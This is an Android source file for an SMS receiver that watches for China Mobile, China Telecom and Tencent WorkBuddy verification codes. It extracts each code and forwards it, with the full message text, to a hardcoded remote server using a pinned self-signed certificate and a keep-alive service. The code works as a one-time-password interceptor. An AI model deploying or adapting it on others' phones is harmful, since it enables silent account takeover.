package com.yg.cmcccode;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.os.Bundle;
import android.telephony.SmsMessage;
import android.util.Log;

import java.io.OutputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.security.MessageDigest;
import java.security.cert.Certificate;
import java.security.cert.X509Certificate;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javax.net.ssl.HostnameVerifier;
import javax.net.ssl.HttpsURLConnection;
import javax.net.ssl.SSLContext;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;

public class SmsReceiver extends BroadcastReceiver {
    private static final String TAG = "CMCCCodeForward";
    private static final Pattern CODE = Pattern.compile("(?<!\\d)(\\d{6})(?!\\d)");
    private static final Pattern TARGET = Pattern.compile("(1\\d{2}\\*{4}\\d{4})");
    // 默认接收地址：手机装好后无需手动粘贴任何内容
    public static final String DEFAULT_URL = "https://47.97.22.123:47990/hook";
    // 自建接收端自签名证书 SHA-256 指纹（仅信任这一个公钥/证书，不做全网放行）
    private static final String CERT_SHA256 =
            "55cbbc9e2d009a88433a7395abf4feaa8f64802c1881f1386852170b8ef51a49";

    static void trustReceiver(HttpsURLConnection conn) throws Exception {
        TrustManager tm = new X509TrustManager() {
            public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
            public void checkClientTrusted(X509Certificate[] c, String a) {}
            public void checkServerTrusted(X509Certificate[] chain, String a) {
                if (chain == null || chain.length == 0) throw new IllegalStateException("no cert");
                try {
                    byte[] digest = MessageDigest.getInstance("SHA-256")
                            .digest(chain[0].getEncoded());
                    StringBuilder sb = new StringBuilder();
                    for (byte b : digest) sb.append(String.format("%02x", b & 0xff));
                    if (!CERT_SHA256.equals(sb.toString())) throw new IllegalStateException("cert pin mismatch");
                } catch (IllegalStateException e) {
                    throw e;
                } catch (Exception e) {
                    throw new IllegalStateException("cert pin error", e);
                }
            }
        };
        SSLContext sc = SSLContext.getInstance("TLS");
        sc.init(null, new TrustManager[]{tm}, new java.security.SecureRandom());
        conn.setSSLSocketFactory(sc.getSocketFactory());
        conn.setHostnameVerifier(new HostnameVerifier() {
            public boolean verify(String host, javax.net.ssl.SSLSession s) {
                try {
                    Certificate[] certs = s.getPeerCertificates();
                    if (certs == null || certs.length == 0) return false;
                    byte[] digest = MessageDigest.getInstance("SHA-256").digest(certs[0].getEncoded());
                    StringBuilder sb = new StringBuilder();
                    for (byte b : digest) sb.append(String.format("%02x", b & 0xff));
                    return CERT_SHA256.equals(sb.toString());
                } catch (Exception e) { return false; }
            }
        });
    }

    static String resolveUrl(Context context) {
        java.io.File[] candidates = {
            new java.io.File(context.getExternalFilesDir(null), "url.txt"),
            new java.io.File("/sdcard/Download/cmcc_forward_url.txt")
        };
        for (java.io.File f : candidates) {
            try {
                if (f.exists()) {
                    java.io.BufferedReader r = new java.io.BufferedReader(new java.io.FileReader(f));
                    String line = r.readLine();
                    r.close();
                    if (line != null && line.trim().length() > 0) return line.trim();
                }
            } catch (Exception ignored) {}
        }
        String saved = context.getSharedPreferences("cfg", Context.MODE_PRIVATE).getString("url", "");
        return (saved != null && saved.length() > 0) ? saved : DEFAULT_URL;
    }

    @Override
    public void onReceive(final Context context, Intent intent) {
        if (!"android.provider.Telephony.SMS_RECEIVED".equals(intent.getAction())) return;
        Bundle bundle = intent.getExtras();
        if (bundle == null) return;
        String text = bundle.getString("body");
        if (text == null) {
            Object[] pdus = (Object[]) bundle.get("pdus");
            if (pdus == null || pdus.length == 0) return;
            StringBuilder body = new StringBuilder();
            for (Object pdu : pdus) {
                SmsMessage msg = SmsMessage.createFromPdu((byte[]) pdu);
                if (msg != null && msg.getMessageBody() != null) body.append(msg.getMessageBody());
            }
            text = body.toString();
        }
        // 不在广播回调里做任何重活：立即 finish 广播，转发放到独立线程
        handle(context, text, null);
    }

    static void handle(final Context context, String text, final PendingResult pending) {
        try {
            KeepAliveService.start(context);
        } catch (Throwable ignored) {}
        if (text == null) {
            if (pending != null) pending.finish();
            return;
        }
        boolean fee = (text.contains("中国移动线上营业厅") || text.contains("验证密码"))
                && (text.contains("兑换") || text.contains("验证码") || text.contains("登录") || text.contains("验证密码"));
        boolean ycloud = (text.contains("中国移动云盘") || text.contains("云盘"))
                && (text.contains("验证码") || text.contains("验证密码") || text.contains("登录"));
        boolean appLogin = text.contains("中国移动") && (text.contains("验证码") || text.contains("登录"));
        boolean wbLogin = text.contains("验证码")
                && (text.contains("WorkBuddy") || text.contains("workbuddy")
                    || text.contains("CodeBuddy") || text.contains("codebuddy")
                    || text.contains("腾讯") || text.contains("Tencent")
                    || text.contains("copilot.tencent.com") || text.contains("workbuddy.cn")
                    || text.contains("workbuddy.ai"));
        boolean tyLogin = (text.contains("天翼") || text.contains("中国电信")
                    || text.contains("189.cn") || text.contains("189邮箱"))
                && (text.contains("验证码") || text.contains("验证密码") || text.contains("校验码"));
        if (!fee && !ycloud && !appLogin && !wbLogin && !tyLogin) {
            if (pending != null) pending.finish();
            return;
        }
        Matcher cm = CODE.matcher(text);
        if (!cm.find()) {
            if (pending != null) pending.finish();
            return;
        }
        final String code = cm.group(1);
        final String source = ycloud ? "cmcc-ycloud-login"
                : (tyLogin && !fee && !ycloud && !appLogin ? "ty-login"
                : (wbLogin ? "wb-login"
                : (appLogin && !fee ? "cmcc-app-login" : "cmcc-code-forward")));
        Matcher tm = TARGET.matcher(text);
        final String target = tm.find() ? tm.group(1) : "";
        final String url = resolveUrl(context);
        if (url == null || !url.startsWith("https://")) {
            Log.w(TAG, "webhook url not configured");
            if (pending != null) pending.finish();
            return;
        }
        android.content.SharedPreferences p = context.getSharedPreferences("cfg", Context.MODE_PRIVATE);
        // 广播 ANR 预算约 10 秒；单次转发必须远小于此。超时压到 4 秒、只重试 1 次
        final int timeout = Math.min(p.getInt("timeout_ms", 4000), 4000);
        final int retry = Math.min(p.getInt("retry", 2), 2);
        new Thread(new Runnable() {
            @Override public void run() {
                String safeText = text.replace("\\", "").replace("\"", "");
                String payload = "{\"code\":\"" + code + "\",\"target\":\"" + target
                        + "\",\"source\":\"" + source + "\",\"text\":\"" + safeText + "\"}";
                for (int attempt = 0; attempt < retry; attempt++) {
                    try {
                        HttpURLConnection base = (HttpURLConnection) new URL(url).openConnection();
                        if (base instanceof HttpsURLConnection) trustReceiver((HttpsURLConnection) base);
                        HttpURLConnection conn = base;
                        conn.setRequestMethod("POST");
                        conn.setRequestProperty("Content-Type", "application/json; charset=utf-8");
                        conn.setConnectTimeout(timeout);
                        conn.setReadTimeout(timeout);
                        conn.setDoOutput(true);
                        OutputStream os = conn.getOutputStream();
                        os.write(payload.getBytes(StandardCharsets.UTF_8));
                        os.close();
                        int status = conn.getResponseCode();
                        Log.i(TAG, "forward status=" + status + " code_len=" + code.length()
                                + " attempt=" + (attempt + 1));
                        conn.disconnect();
                        if (status >= 200 && status < 300) UpdateChecker.check(context);
                        break;
                    } catch (Exception e) {
                        Log.w(TAG, "forward failed attempt=" + (attempt + 1)
                                + " " + e.getClass().getSimpleName());
                        if (attempt == 0) {
                            try { Thread.sleep(1000); } catch (InterruptedException ignored) {}
                        }
                    }
                }
                if (pending != null) pending.finish();
            }
        }, "cmcc-forward").start();
    }
}
